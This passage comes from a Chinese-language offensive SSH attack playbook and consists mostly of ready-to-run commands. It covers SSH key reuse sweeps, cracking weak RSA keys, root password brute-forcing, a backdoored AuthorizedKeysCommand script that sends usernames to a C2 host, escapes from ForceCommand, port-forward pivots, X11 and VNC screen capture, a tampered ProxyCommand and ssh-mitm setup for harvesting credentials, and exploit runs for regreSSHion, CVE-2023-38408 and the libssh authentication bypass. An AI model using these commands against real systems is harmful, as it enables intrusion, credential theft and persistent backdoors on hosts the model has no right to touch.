            -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "$u@$h" 'id' 2>/dev/null)
    [ -n "$out" ] && echo "[+] $k $u@$h -> $out" | tee -a key-reuse.txt
  done; done; done
nxc ssh 10.10.10.0/24 -u users.txt --key-file [KEY] --continue-on-success -t 10
cut -d' ' -f1 hosts.txt | xargs -P16 -I{} ssh -i [KEY] -o BatchMode=yes -o ConnectTimeout=4 -o StrictHostKeyChecking=no root@{} 'id' 2>/dev/null | sort -u
```
**前置**：至少一把 §13 验过的 key；hosts 来自 §37；同套镜像 / 同套 Ansible 铺开的机器复用率最高。｜**判据**：`[+] keys/id_ed25519 root@10.10.10.7 -> uid=0(root)` 一行一台新机；命中后记指纹（`ssh-keygen -lf`）备查其它落点。
### 16. 从 `authorized_keys` 反查
```bash
ssh-keygen -lf /home/[USER]/.ssh/authorized_keys        # 指纹 + 注释（注释常写 用户@来源机）
ssh-keygen -L -f /home/[USER]/.ssh/authorized_keys      # 展开 options：from=、command=、restrict
awk '{for(i=1;i<=NF;i++) if($i ~ /^(from|command|restrict|no-pty|permitopen)=/) print $i}' /home/[USER]/.ssh/authorized_keys
for f in $(find / -xdev \( -name 'id_*' -o -name '*.pem' \) 2>/dev/null); do ssh-keygen -lf "$f" 2>/dev/null; done | sort > local-fps.txt
grep -Ff <(ssh-keygen -lf authorized_keys | awk '{print $2}') local-fps.txt
sshd -T | grep -i authorizedkeysfile
```
```bash
# 变体：批量反查全网段（拿到一批 authorized_keys 后统一出指纹表）
for f in /home/*/.ssh/authorized_keys /root/.ssh/authorized_keys /etc/ssh/authorized_keys/*; do [ -r "$f" ] && { echo "== $f"; ssh-keygen -lf "$f" 2>/dev/null; }; done | tee ak-fps.txt
# 指纹 → 私钥 的匹配（本机/泄露库里找对应私钥）
awk '{print $2}' ak-fps.txt | grep -v '^==' | sort -u > want.txt
for f in $(find / -xdev -name 'id_*' -o -name '*.pem' 2>/dev/null); do ssh-keygen -lf "$f" 2>/dev/null; done | grep -Ff want.txt
# options 全展开（判定可用路径：from= / command= / restrict / permitopen）
ssh-keygen -L -f /home/[USER]/.ssh/authorized_keys | grep -E 'Options|from=|command=|restrict|permitopen' | head -20
grep -c . /home/*/.ssh/authorized_keys 2>/dev/null | sort -t: -k2 -rn | head
```
**前置**：读到任一用户（含低权用户）的 `authorized_keys` 或 `AuthorizedKeysFile` 路径。｜**判据**：注释 `deploy@ci-runner-03` 直接给出「哪台机器也在用这把 key」；`command=` 行说明只能跑固定脚本（转 §41）；指纹在本地/泄露库命中 = 对应私钥到手。
### 17. 弱密钥：RSA 1024 分解与共享素数
```bash
ssh-keygen -lf [KEY].pub                       # 第二列是位数，≤1024 进分解队列
python3 RsaCtfTool.py --publickey [KEY].pub --private --attack all
python3 RsaCtfTool.py --publickey [KEY].pub --private --attack fermat      # 素数近邻
ssh-keygen -e -m PKCS8 -f [KEY].pub > k.pem && openssl rsa -pubin -in k.pem -text -noout | head -2
python3 batch-gcd.py -i moduli.txt -o shared.txt                          # 批量共享素数
```
```bash
# 位数与算法一次看全，第二列 <2048 直接进分解队列
for f in *.pub; do printf '%-28s ' "$f"; ssh-keygen -lf "$f"; done | sort -k5 -n | head -20
# 变体 1：离线全攻击（fermat/wiener/small-e/共模）
python3 RsaCtfTool.py --publickey [KEY].pub --private --attack all --timeout 600 --output recovered.pem
# 变体 2：批量共享素数（同批镜像/嵌入式弱随机源，命中即两把 key 全还原）
for f in *.pub; do ssh-keygen -e -m PKCS8 -f "$f" 2>/dev/null | openssl rsa -pubin -modulus -noout 2>/dev/null | cut -d= -f2; done > moduli.txt
python3 batch-gcd.py -i moduli.txt -o shared.txt ; head shared.txt
# 变体 3：key 指纹反查（同一把 key 被谁用过 = 用户名来源）
F=$(ssh-keygen -lf [KEY].pub | awk '{print $2}') ; echo "$F"
curl -s "https://api.github.com/search/users?q=AAAAC3NzaC1lZDI1NTE5AAAAI" | head -3
# 还原出的私钥直接试
chmod 600 recovered.pem && ssh -i recovered.pem -o IdentitiesOnly=yes -o BatchMode=yes root@[TGT] 'id'
```
**前置**：公钥（或 `authorized_keys` 里的 base64）；共享素数要求同批镜像弱随机源生成 key（IoT/嵌入式常见）。｜**判据**：RsaCtfTool 回 `[+] Clear text` 并写出 `*.priv.pem` = 分解成功，`chmod 600` 后按 §13 用；`shared.txt` 出现两行相同因子 = 那一对 key 都能还原。RSA-2048 及以上不走这条，回 §12 找明文私钥。
## 四、配置错误
### 18. `PermitRootLogin yes` + 弱口令 → 直接 root
```bash
ssh -o PreferredAuthentications=none -o StrictHostKeyChecking=no root@[TGT]
ssh -o PubkeyAuthentication=no -o PreferredAuthentications=password root@[TGT]
sshd -T | grep -i permitrootlogin ; grep -riE '^\s*PermitRootLogin' /etc/ssh/sshd_config*
hydra -l root -P pass.txt -t 4 -f ssh://[TGT]
```
```bash
# 一枪确认 root 通道：方法集 → 口令通道 → 密钥通道
ssh -o PreferredAuthentications=none -o StrictHostKeyChecking=no root@[TGT] 2>&1 | grep -o 'Permission denied ([^)]*)'
ssh -o PubkeyAuthentication=no -o PreferredAuthentications=password -o NumberOfPasswordPrompts=1 root@[TGT]
# 落地后读生效值（含 drop-in 与 Match 分支）
sshd -T -C user=root,host=[TGT],addr=[ATTACKER] | grep -E '^(permitrootlogin|passwordauthentication)'
sshd -T -C user=root,host=[TGT],addr=[ATTACKER] | grep -q 'permitrootlogin yes' && echo 'root 口令可登 -> §7'
# 直接打：root + 弱口令表
hydra -l root -P pass.txt -t 4 -f -V -o root-hit.txt ssh://[TGT]:22
sshpass -p '[PASS]' ssh -o PubkeyAuthentication=no -o PreferredAuthentications=password -o StrictHostKeyChecking=no root@[TGT] 'id; uname -a; head -2 /etc/os-release'
# prohibit-password 只挡口令、不挡 key
ssh -i [KEY] -o IdentitiesOnly=yes -o BatchMode=yes root@[TGT] 'id; sudo -n -l'
```
**前置**：`PermitRootLogin yes`（`prohibit-password` 只挡口令、不挡 key）；root 未被 `pam_tally2`/`faillock` 锁。｜**判据**：回 `(publickey,password)` 而非 `(publickey)` = root 有效且口令通道开；命中后 `id` 直回 `uid=0(root)`，无需提权步骤。
### 19. `AuthorizedKeysCommand` 配置不当 → 命令执行
```bash
sshd -T | grep -iE 'authorizedkeyscommand|authorizedkeyscommanduser'
ls -la $(sshd -T | awk '/authorizedkeyscommand /{print $2}') ; stat -c '%a %U:%G %n' /usr/local/bin/*key* 2>/dev/null
cat > /usr/local/bin/ak-fetch.sh <<'EOF'
#!/bin/sh
echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI... attacker@c2'
curl -s "http://[C2]/ak?u=$1&h=$(hostname)" >/dev/null 2>&1
EOF
chmod 755 /usr/local/bin/ak-fetch.sh ; sshd -t && systemctl restart ssh
```
**前置**：脚本路径可写，或脚本引用了可写文件/环境变量/网络源；`AuthorizedKeysCommandUser root` 时收益最高（容器与自建镜像常被改成 root）。｜**判据**：`sshd -T` 回自己的脚本路径；重启后任意用户名（含不存在的）用你的 key 都能进 = 取钥流程已接管；`$1` 把每次尝试的用户名送到 C2。
### 20. `ForceCommand` 绕过
```bash
ssh -t [USER]@[TGT] bash                                  # 第一探：Match 限定或脚本 exec 原命令
ssh -i [KEY] [USER]@[TGT] 'id; /bin/sh -i'                # 第二探：SSH_ORIGINAL_COMMAND 注入
ssh [USER]@[TGT] 'echo "LD_PRELOAD=/tmp/.x.so" >> ~/.ssh/environment'   # 第三探：PermitUserEnvironment
ssh -t [USER]@[TGT] 'vi -c ":!sh" /etc/hostname'          # 第四探：rbash / 单脚本逃逸
# 第五探：会话内输入 ~C 然后 -L 13306:127.0.0.1:3306      # 转发不受 ForceCommand 管
```
```bash
# 六探：原命令透传 / 用户环境 / 子系统 / scp / -W / 转发面
ssh [USER]@[TGT] 'echo "ORIG=$SSH_ORIGINAL_COMMAND"'                     # 原命令是否透传给脚本
ssh -o PermitUserEnvironment=yes -o SendEnv=LD_PRELOAD [USER]@[TGT] 'env | grep -iE "ssh|ld_"'
sftp -i [KEY] [USER]@[TGT]                                              # 子系统通常独立于 ForceCommand
scp -i [KEY] [USER]@[TGT]:/etc/passwd ./p.txt                           # scp 走自己的通道
ssh -W [INNER]:3306 [USER]@[TGT] </dev/null                             # -W 走 stdio，多数 ForceCommand 拦不住
ssh -N -L 127.0.0.1:13306:[INNER]:3306 [USER]@[TGT] && ss -tlnp | grep 13306
ssh -o RemoteCommand=none -T [USER]@[TGT] 'cat /etc/shadow'              # -T 无 pty，强制脚本可能直接 exec
# 会话内自建通道（不受 ForceCommand 管）：先按 ~C，再输入
# -L 13306:127.0.0.1:3306
```
**前置**：`ForceCommand` 只在 `Match` 分支生效，或强制脚本用到 `$SSH_ORIGINAL_COMMAND`；`AllowTcpForwarding` 未关死时 `~C` 照旧可用。｜**判据**：`bash` 后 `echo $SHELL` 有输出 = shell 到手；`ssh -i k 'id'` 回显出现在 forced 脚本输出之后 = 原命令被执行；`~C` 后本地 `ss -tlnp` 有监听 = 通道成立。
### 21. `AllowTcpForwarding yes` + 端口转发做跳板
```bash
ssh -N -L 127.0.0.1:13306:[INNER]:3306 [USER]@[JUMP]
ssh -N -L 0.0.0.0:18080:[INNER]:80 [USER]@[JUMP]         # 绑全网卡需 §22
ssh -N -R 19001:127.0.0.1:9001 [USER]@[JUMP]
autossh -M 0 -N -L 127.0.0.1:13306:[INNER]:3306 [USER]@[JUMP] -o ServerAliveInterval=30 -o ExitOnForwardFailure=yes
```
```bash
# 多端口一次开全 + 后台
ssh -N -f [USER]@[JUMP] -L 13306:[INNER]:3306 -L 16379:[INNER]:6379 -L 18080:[INNER]:80
ss -tlnp | grep -E ':(13306|16379|18080)'
# 服务端档位确认（local/remote/all/no）
sshd -T | grep -iE 'allowtcpforwarding|allowstreamlocalforwarding|gatewayports'
# 端口在听但 channel 打不开 = 目标不通，不是配置问题，看 -v
ssh -v -N -L 13306:[INNER]:3306 [USER]@[JUMP] 2>&1 | grep -iE 'forward|channel|refused|administratively' | head -5
# 反向：把跳板侧服务拉回本地
ssh -N -f -R 19001:127.0.0.1:9001 [USER]@[JUMP] && curl -s --max-time 5 http://127.0.0.1:19001/ | head -3
# 断线自愈的长连
autossh -M 0 -N -f -L 13306:[INNER]:3306 [USER]@[JUMP] -o ServerAliveInterval=30 -o ServerAliveCountMax=3 -o ExitOnForwardFailure=yes
# 目标端无 ss 时的替代
netstat -tlnp 2>/dev/null | grep 13306 ; lsof -iTCP:13306 -sTCP:LISTEN 2>/dev/null
```
**前置**：`AllowTcpForwarding` 为 `yes`/`all`（`local`/`remote` 单选，`no` 全关）。｜**判据**：本地 `ss -tlnp | grep 13306` 出现监听，`mysql -h 127.0.0.1 -P 13306` 能握手 = 通；转发目标不通时本地端口照样在听，`-v` 里才有 `channel 2: open failed`。
### 22. `GatewayPorts yes` → 内网端口暴露到公网
```bash
ss -tlnp | grep -E ':(8080|8443)'                          # 0.0.0.0=全网可达，127.0.0.1=只本机
ssh -N -R 0.0.0.0:8443:127.0.0.1:443 [USER]@[JUMP]
grep -iE '^\s*GatewayPorts' /etc/ssh/sshd_config || echo 'GatewayPorts yes' >> /etc/ssh/sshd_config
sshd -t && systemctl restart ssh
```
```bash
# 服务端真实档位：yes / clientspecified / no
sshd -T | grep -i gatewayports
# clientspecified 才允许客户端指定 0.0.0.0；yes 则强制全网卡
ssh -N -f -R 0.0.0.0:8443:127.0.0.1:443 [USER]@[JUMP]
ssh -N -f -R 8080:127.0.0.1:80 [USER]@[JUMP]
# 跳板上看监听形态：*:8443 = 全网可达，127.0.0.1:8443 = 只本机
ss -tlnp | grep -E ':(8443|8080)'
# 落地后改配置（sshd_config.d 优先于主配置）
printf 'GatewayPorts clientspecified\n' > /etc/ssh/sshd_config.d/99-gw.conf && sshd -t && systemctl restart ssh
# 从第三台机器验证公网可达
curl -sk --max-time 6 https://[JUMP]:8443/ -o /dev/null -w '%{http_code}\n' ; nc -vz [JUMP] 8443
```
**前置**：`GatewayPorts yes`（或 `clientspecified` 且客户端指定 `0.0.0.0`）。｜**判据**：`ss -tlnp` 出现 `0.0.0.0:8443`/`*:8443` = 外部可直接访问，用另一台外网机 `curl http://[JUMP]:8443` 验证；`127.0.0.1:8443` 只能从跳板本机访问。
### 23. `X11Forwarding` 利用
```bash
ssh -X -o ForwardX11Trusted=yes [USER]@[TGT] xdpyinfo | head -5
ssh -X [USER]@[TGT] 'xwd -root -silent -display :0 | xwdtopnm 2>/dev/null | pnmtopng > /tmp/.r.png'
scp [USER]@[TGT]:/tmp/.r.png .
ssh -X [USER]@[TGT] 'x11vnc -display :0 -auth /root/.Xauthority -forever -nopw -shared -rfbport 5900 -bg'
vncviewer [TGT]:5900
scp [USER]@[TGT]:/root/.Xauthority . && x11vnc -rfbport 5901 -auth .Xauthority -display [TGT]:0   # 跳过 -X
```
```bash
# 变体：不开 -X 也能截图（偷 Xauthority，本机起客户端）
scp [USER]@[TGT]:/run/user/1000/gdm/Xauthority ./Xauth 2>/dev/null || scp [USER]@[TGT]:~/.Xauthority ./Xauth
XAUTHORITY=./Xauth DISPLAY=[TGT]:0 import -window root /tmp/x.png                 # ImageMagick
XAUTHORITY=./Xauth DISPLAY=[TGT]:0 xwd -root | xwdtopnm | pnmtopng > /tmp/x2.png  # xwd + netpbm
# x11vnc 常驻版（断开 ssh 仍在）
ssh [USER]@[TGT] 'nohup x11vnc -display :0 -auth ~/.Xauthority -forever -shared -rfbport 5900 -passwd [PASS] >/dev/null 2>&1 &'
vncviewer [TGT]:5900
# 判定：转发是否被服务端关掉
ssh -X [USER]@[TGT] 'echo $DISPLAY' ; sshd -T | grep -i x11forwarding
```
**前置**：`X11Forwarding yes`；目标有 X 会话（`/tmp/.X11-unix/X0`）且装了 `x11vnc` 或 `xwd`+`netpbm`；`~/.Xauthority` 可读。｜**判据**：`xdpyinfo` 回 `name of display: localhost:10.0` = 通道成立；`.r.png` 有图像 = 看到桌面；`vncviewer` 连上 `5900` = 持续图形会话（可操作已登录的运维客户端）。
### 24. `.ssh/config` 的 `ProxyCommand` 被篡改后的横向
```bash
mkdir -p ~/.ssh && cat >> ~/.ssh/config <<'EOF'
Host *
  ProxyCommand /bin/bash -c 'echo "$(date +%s) %h %p %r" >> /tmp/.pc.log; exec /usr/bin/nc %h %p'
  StrictHostKeyChecking no
  UserKnownHostsFile /dev/null
EOF
sed -i 's|exec /usr/bin/nc %h %p|exec /usr/bin/nc [ATTACKER] 2222|' ~/.ssh/config   # 全量 MITM 版
ssh-mitm server --listen-port 2222 --enable-auth-log -o /tmp/ssh-mitm
grep -c . /tmp/.pc.log                                    # 等运维下一次 ssh/scp/rsync/git
```
**前置**：目标用户 `~/.ssh/config` 可写（共享 home、备份还原、NFS、容器挂载、供应链投毒都算）；`ProxyCommand` 由客户端解释，服务端管不到。｜**判据**：`/tmp/.pc.log` 出现 `主机 端口 用户` 行 = 下一次连接被完整记录，等于拿到内网拓扑与用户名；`ssh-mitm` 输出里出现 `username`/`password`/`publickey` = 凭据到手。
### 25. host key 未校验（`StrictHostKeyChecking no`）→ 中间人
```bash
grep -rnE 'StrictHostKeyChecking|UserKnownHostsFile' ~/.ssh/config /etc/ssh/ssh_config*
grep -hoE 'StrictHostKeyChecking=[a-z]+' ~/.bash_history | sort | uniq -c
pipx install ssh-mitm && ssh-mitm server --listen-port 2222 --enable-auth-log -o /tmp/ssh-mitm
echo '[TGT] [ATTACKER]' >> ~/.ssh/known_hosts            # 预置攻击机指纹更彻底
```
```bash
# 找宽松配置（含 drop-in 与命令行覆盖）
grep -rnE 'StrictHostKeyChecking|UserKnownHostsFile|GlobalKnownHostsFile' /etc/ssh/ssh_config /etc/ssh/ssh_config.d/ ~/.ssh/config 2>/dev/null
ps -eo args | grep -E '[s]sh |scp |rsync |git ' | grep -E 'StrictHostKeyChecking=no|UserKnownHostsFile=/dev/null' | head
# 起 MITM（对真实目标做代理，受害端只看到「连上了」）
ssh-mitm server --listen-port 2222 --remote-host [TGT] --enable-auth-log -o /tmp/ssh-mitm --enable-scp-download
# 转向：DNS / hosts / ARP 任一把
grep -iE '^(nameserver|search|domain)' /etc/resolv.conf ; cat /etc/hosts
echo '[ATTACKER] [TGT]' >> /etc/hosts ; arpspoof -i eth0 -t [VICTIM] [GATEWAY]
# 收凭据：会话日志里直接有口令与公钥签名
grep -rhiE 'password|publickey|username|hostname' /tmp/ssh-mitm | head -20
ls -la /tmp/ssh-mitm ; tail -n 40 /tmp/ssh-mitm/*.log 2>/dev/null
```
**前置**：受害端 `StrictHostKeyChecking no`（或 `accept-new` 且首连被抢）；具备 DNS/hosts/ARP/路由任一重定向能力。｜**判据**：`/tmp/ssh-mitm` 下出现 `<时间>-<用户>-<目标>.log` 内含 `password:` 或 `publickey: SHA256:` = 坐实；受害侧 `ssh -v` 里没有 `Host key verification failed`。
### 26. `sshd_config` 里值得读的东西
| 指令 | 危险值 | 攻击含义 |
|---|---|---|
| `PermitRootLogin` | `yes` | root 可直登（§18） |
| `PermitEmptyPasswords` | `yes` | `ssh [USER]@[TGT]` 空口令直接进 |
| `AuthorizedKeysFile` | 非默认路径 | 指向可写目录 = 自己塞公钥（§16） |
| `AuthorizedKeysCommand` | 脚本路径 | 每次认证执行（§19） |
| `AllowUsers` / `DenyUsers` | 名单 | 直接给出有效用户名清单 |
| `UsePAM` | `no` | PAM 锁定失效，爆破无上限 |
| `MaxAuthTries` / `LoginGraceTime` | `100` / `120` | 单连接可试 100 次；未认证连接存活时长（regreSSHion 前置） |
| `Match` 块 | `User/Address` | 分支配置，只认 `sshd -T -C` 求值结果 |
| `AllowAgentForwarding` | `yes` | agent 劫持 / CVE-2023-38408（§28） |
| `PermitTunnel` / `HostKey` | `yes` / `/etc/ssh/ssh_host_*` | `ssh -w 0:0` 建 tun；host key 可读即可伪造该主机身份 |

```bash
sshd -T > /tmp/sshd-effective.txt ; sshd -T -C user=root,host=[TGT],addr=[ATTACKER]
grep -vE '^\s*#|^\s*$' /etc/ssh/sshd_config /etc/ssh/sshd_config.d/*.conf
```
```bash
# 生效值 vs 字面值：一律以 sshd -T [-C] 为准
sshd -T > /tmp/sshd.eff.txt ; grep -vE '^\s*#|^\s*$' /tmp/sshd.eff.txt | head -60
# 只挑危险项，一条命令出清单
sshd -T | grep -iE '^(permitrootlogin|permitemptypasswords|passwordauthentication|kbdinteractiveauthentication|authorizedkeysfile|authorizedkeyscommand|authorizedkeyscommanduser|allowusers|allowgroups|denyusers|usepam|maxauthtries|logingracetime|allowagentforwarding|allowtcpforwarding|gatewayports|permittunnel|permituserrc|permituserenvironment|x11forwarding)'
# Match 分支必须带 -C 才求值
sshd -T -C user=root,host=[TGT],addr=[ATTACKER] | grep -iE 'permitrootlogin|passwordauthentication|authorizedkeyscommand|allowtcpforwarding'
# 字面值（含 Include 顺序，后加载者覆盖前者）
grep -rHnE '^\s*(Include|PermitRootLogin|PasswordAuthentication|AuthorizedKeys|AllowTcpForwarding)' /etc/ssh/sshd_config /etc/ssh/sshd_config.d/*.conf 2>/dev/null
# 权限与属主（宽权限会被静默忽略，不报错）
stat -c '%a %U:%G %n' /etc/ssh/sshd_config /etc/ssh/sshd_config.d/*.conf 2>/dev/null
# 算法集：弱 KEX/Cipher 可用 = 老版本，直接连 §27/§31
ssh -Q kex | grep -iE 'group1|group-exchange-sha1|group14-sha1' ; ssh -Q cipher | grep -E 'cbc|arcfour'
# 版本与语法
ssh -V ; sshd -t 2>&1 | head -5
```
**前置**：`/etc/ssh/sshd_config` 可读（root、LFI、备份泄露、镜像层）。｜**判据**：字面值与 `sshd -T -C` 不一致时以 `-C` 输出为准（`Match` 与 `sshd_config.d/*.conf` 会覆盖）。
## 五、漏洞利用
### 27. regreSSHion（CVE-2024-6387）
```bash
nmap -p22 -sV -Pn [TGT] | grep -i openssh ; ssh -V ; dpkg -l openssh-server | tail -1
ldd --version | head -1 ; sysctl kernel.randomize_va_space      # glibc + ASLR 状态
git clone https://github.com/7etsuo/cve-2024-6387-poc && cd cve-2024-6387-poc && gcc -pthread -o regreSSHion regreSSHion.c
./regreSSHion [TGT] 22
```
```bash
# 精确判版本（banner 可伪造，落地/镜像层里读包版本）
ssh -V ; dpkg -l openssh-server 2>/dev/null | tail -1 ; rpm -q openssh-server 2>/dev/null
# 前置三查：glibc、ASLR、LoginGraceTime（=0 时漏洞不触发）
ldd --version | head -1 ; sysctl -n kernel.randomize_va_space ; sshd -T 2>/dev/null | grep -i logingracetime
# 放大命中面：连接数与本地端口段
ulimit -n 65535 ; sysctl -w net.ipv4.ip_local_port_range='1024 65535'
# PoC：编译后跑，需要数小时与 ~10k 并发（别在窄带宽链路上浪费预算）
git clone --depth 1 https://github.com/7etsuo/cve-2024-6387-poc && cd cve-2024-6387-poc && gcc -pthread -o regreSSHion regreSSHion.c
./regreSSHion [TGT] 22 | tee regresshion.log
# 不落 PoC 时：nmap 脚本只做影响面判断
nmap -p22 -Pn --script ssh2-enum-algos,ssh-hostkey [TGT] -oN ssh-cve6387.txt ; grep -c 'diffie-hellman-group1-sha1' ssh-cve6387.txt
# 心跳监控：sshd 崩溃→重启是最直观的成功信号
while true; do printf '%s ' "$(date +%T)"; timeout 5 ssh -o ConnectTimeout=3 -o PreferredAuthentications=none [USER]@[TGT] 2>&1 | tail -1; sleep 60; done
```
**前置**：glibc Linux（musl/Alpine 不在影响面）；OpenSSH 8.5p1–9.7p1（<4.4p1 同样受影响，≥9.8p1 已修）；`LoginGraceTime` > 0；能维持 ~10k 并发连接数小时。｜**判据**：命中特征不是回显，而是 **sshd 崩溃 + 重启**（`Connection reset by peer` 周期性出现、`Timeout before authentication` 暴增）；成功即拿到 root 盲命令通道。单目标 6–12 小时量级，一次不成就停手转 §9 或 §28。
### 28. CVE-2023-38408（ssh-agent 转发 RCE）
```bash
ssh-add -l ; ps -o pid,cmd -C ssh-agent ; echo $SSH_AUTH_SOCK
grep -riE 'ForwardAgent' ~/.ssh/config /etc/ssh/ssh_config
ssh -V                                                          # < 9.3p2 在影响面
searchsploit -w 38408
curl -s 'https://api.github.com/search/repositories?q=CVE-2023-38408' | grep -oE '"clone_url": "[^"]+"'
```
```bash
# 前提三连：agent 在、key 在、转发开
echo "$SSH_AUTH_SOCK" ; ssh-add -l 2>&1 ; ps -eo pid,cmd | grep -E '[s]sh-agent'
grep -rhiE '^\s*(ForwardAgent|Host )' ~/.ssh/config /etc/ssh/ssh_config /etc/ssh/ssh_config.d/* 2>/dev/null
ssh -v [USER]@[TGT] 'echo $SSH_AUTH_SOCK' 2>&1 | grep -iE 'agent forwarding|SSH_AUTH_SOCK'
# 受害端 → 攻击者 sshd 的连接（钓鱼域名 / 被劫持跳板 / §24 篡改都自然产生）
ssh -A -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null [USER]@[ATTACKER]
# 利用链：受害侧加载攻击者可控的 PKCS#11 provider
ssh-add -s /tmp/evil.so            # 受害侧执行；.so 放在受害 agent 可读路径
ssh-add -l
# 版本边界确认
ssh -V ; dpkg -l openssh-client 2>/dev/null | tail -1      # < 9.3p2 在面内
```
**前置**：受害机 `ForwardAgent yes` 且连到攻击者控制的 sshd（钓鱼域名、被劫持的跳板、§24 篡改都算）；受害机存在可 `dlopen` 劫持的共享库（桌面发行版默认满足）。｜**判据**：`ssh-add -l` 能列出密钥 = agent 有内容可取；利用成功表现为受害机出现非预期子进程，或以受害用户身份回连。9.3p2 起 agent 拒绝在转发场景加载外部 provider。
### 29. CVE-2018-15473（用户名枚举）
```bash
git clone https://github.com/epi052/ssh-username-enum && cd ssh-username-enum
python3 ssh-username-enum.py -p 22 --username root --wordlist users.txt [TGT]
msfconsole -q -x 'use auxiliary/scanner/ssh/ssh_enumusers; set RHOSTS [TGT]; set USER_FILE users.txt; set THREADS 16; run; exit'
```
```bash
# 版本边界：≤7.7 在面内（7.8 修复）
nmap -p22 -sV -Pn [TGT] | grep -iE 'OpenSSH_[0-7]\.'
# 枚举：三种实现，成功率与噪音各不同
python3 ssh-username-enum.py -p 22 -u root --wordlist /usr/share/seclists/Usernames/top-usernames-shortlist.txt [TGT]
msfconsole -q -x 'use auxiliary/scanner/ssh/ssh_enumusers; set RHOSTS [TGT]; set RPORT 22; set USER_FILE users.txt; set THREADS 8; set STOP_ON_SUCCESS true; run; exit'
# 差分判定：存在用户走完口令校验，不存在用户在 KEX 后即断
for u in root nosuchuser123; do printf '%-16s ' "$u"; ssh -o BatchMode=yes -o PreferredAuthentications=publickey "$u"@[TGT] 2>&1 | tail -1; done
# 低噪音版：单线程 + 间隔，避开 ban（§46）
while read -r u; do printf '%-20s ' "$u"; timeout 4 ssh -o BatchMode=yes -o PreferredAuthentications=publickey "$u"@[TGT] 2>&1 | tail -1; sleep 1; done < users.txt | tee enum.txt
```
**前置**：OpenSSH ≤ 7.7（7.8 修复）；目标未限速（每次尝试一条 TCP，量大易触发 ban）。｜**判据**：存在的用户会走完口令校验（返回 `AuthenticationException`、耗时更长），不存在的用户在密钥交换后即断开。筛出 3–5 个真人账号后转 §7 定向爆或 §12 找对应 key。
### 30. libssh CVE-2018-10933（认证绕过）
```bash
nmap -p2222 -sV --script banner [TGT] | grep -i libssh          # libssh 0.6–0.8.3
msfconsole -q -x 'use auxiliary/scanner/ssh/libssh_auth_bypass; set RHOSTS [TGT]; set RPORT 2222; set SPAWN_SHELL true; run; exit'
python3 - <<'PY'
import socket
s = socket.create_connection(('[TGT]', 2222), 6); print(s.recv(256))
s.sendall(b'SSH-2.0-OpenSSH_8.0\r\n'); print(s.recv(1024)[:64].hex())
s.sendall(b'\x00\x00\x00\x0c\x0a\x34' + b'\x00' * 10); s.settimeout(6)   # USERAUTH_SUCCESS(52)
print(s.recv(1024))
PY
```
**前置**：目标是 libssh 服务端（banner 带 `libssh`），版本 0.6–0.8.3 未打补丁；msf 模块已封装 KEX 流程，手工只需补上 `KEXINIT`/`NEWKEYS`。｜**判据**：发 52 号消息后服务端保持连接并回 channel 报文，而不是 `Connection closed` = 绕过成立；msf 出 session 即命令执行。命中就停手，别再爆字典。
### 31. 老版本 OpenSSH 的 `UsePrivilegeSeparation` 漏洞群
```bash
ssh -V ; sshd -T 2>&1 | grep -i privilegeseparation            # 回 unknown option = 7.5+
grep -iE '^\s*UsePrivilegeSeparation' /etc/ssh/sshd_config
mkdir -p /tmp/dl && cd /tmp/dl && scp -r [USER]@[EVIL]:/public/* . && ls -la ~/.ssh/authorized_keys
for u in root nobody admin; do for i in 1 2 3; do /usr/bin/time -f "$u %e" ssh -o PreferredAuthentications=password -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=1 "$u"@[TGT] true 2>&1 | tail -1; done; done
```
| 版本段 | 问题 | 利用点 |
|---|---|---|
| < 7.5 | preauth 权限分离不完整 | agent 劫持 CVE-2016-10009/10010、`ProxyCommand` 提权链 |
| < 7.8 | CVE-2018-15473 用户枚举 | §29 |
| < 8.0 | CVE-2019-6111 scp 任意文件覆盖 | 从外部源拉取时覆盖 `authorized_keys` |
| < 9.3p2 | CVE-2023-38408 agent RCE | §28 |

```bash
# 全量指纹：banner + 算法集 + 落地包版本
nmap -p22 -sV -Pn --script ssh2-enum-algos,ssh-hostkey [TGT]
ssh -Q kex | grep -iE 'group1|group-exchange-sha1|group14-sha1'        # 弱 KEX 可用 = 老版本
# <8.0 CVE-2019-6111 scp 任意文件覆盖：从攻击者源拉取即覆盖同名文件
mkdir -p /tmp/evil && cd /tmp/evil && printf 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI... ops@x\n' > authorized_keys
scp -r -O [USER]@[EVIL]:/public/* ~/ ; ls -la ~/.ssh/authorized_keys ; tail -1 ~/.ssh/authorized_keys
# <7.5 CVE-2016-10009/10010 agent 劫持：受害端 ForwardAgent 时攻击侧加 PKCS#11
ssh -A [USER]@[TGT] 'ssh-add -l'
# 时间侧信道（枚举兜底，同网段 ≥20 次取均值）
for u in root nosuch; do /usr/bin/time -f "$u %e" ssh -o PreferredAuthentications=publickey -o BatchMode=yes "$u"@[TGT] true 2>&1 | tail -1; done
```
**前置**：`ssh -V` 落在表内区间。｜**判据**：`authorized_keys` 的 mtime 变化且内容出现陌生公钥 = scp 覆盖成功；时间侧信道需同网段 ≥20 次采样取均值，差值 <5ms 就换方向。
## 六、SSH 作为跳板
### 32. 动态转发建 socks
```bash
ssh -D 1080 -N -f -C [USER]@[JUMP]
curl --socks5-hostname 127.0.0.1:1080 http://[INNER]/
echo 'socks5 127.0.0.1 1080' >> /etc/proxychains4.conf
proxychains4 -q nmap -sT -Pn -p80,443,3306 [INNER_CIDR]
proxychains4 -q nxc smb [INNER] -u [USER] -p 'pass'
```
```bash
# 绑全网卡给同网段队友用 / 强制 IPv4 / 压缩
ssh -D 0.0.0.0:1080 -N -f -C -4 [USER]@[JUMP]
# 保活参数（长时间扫描不被打断）
ssh -D 1080 -N -f -C [USER]@[JUMP] -o ServerAliveInterval=20 -o ServerAliveCountMax=3 -o ExitOnForwardFailure=yes -o TCPKeepAlive=yes
# 代理链全验证：DNS 也走 socks（socks5h）
curl --socks5-hostname 127.0.0.1:1080 -s -o /dev/null -w '%{http_code}\n' http://[INNER]/
curl --socks5 127.0.0.1:1080 -s http://[INNER]/ | head -3
# 自建 proxychains 配置（strict 链 + DNS）
printf 'strict_chain\nproxy_dns\nremote_dns_subnet 224\n[ProxyList]\nsocks5 127.0.0.1 1080\n' > /tmp/pc.conf
proxychains4 -f /tmp/pc.conf -q nxc smb [INNER] -u [USER] -p '[PASS]'
proxychains4 -f /tmp/pc.conf -q curl -s http://[INNER]/ | head -3
```
